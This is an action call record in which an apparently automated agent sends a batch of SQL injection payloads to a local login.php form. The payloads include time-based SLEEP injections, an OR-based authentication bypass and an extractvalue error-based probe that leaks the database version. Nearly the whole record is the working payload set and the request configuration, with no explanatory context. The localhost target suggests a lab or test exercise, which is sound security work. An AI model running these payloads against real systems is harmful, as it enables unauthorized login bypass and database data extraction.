# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"login.php 时间盲注测试, 用 SLEEP 与报错函数对照基线响应时间","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params::row(p)}}","username":"{{params::row(u)}}"},"fuzztag":true,"max-body-size":120,"max-requests":8,"method":"POST","redirect-times":0,"timeout":20,"url":"http://127.0.0.1:33085/login.php","variables":{"p":["x","x","x","x","SLEEP(5)","x","x","x"],"u":["admin","admin' AND SLEEP(5)-- -","' OR SLEEP(5)-- -","' OR IF(1=1,SLEEP(5),0)-- -","' OR SLEEP(5)-- -","admin' AND extractvalue(1,concat(0x7e,version()))-- -","admin' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -","admin\" AND SLEEP(5)-- -"]}},"identifier":"sqli_time_login"}
```

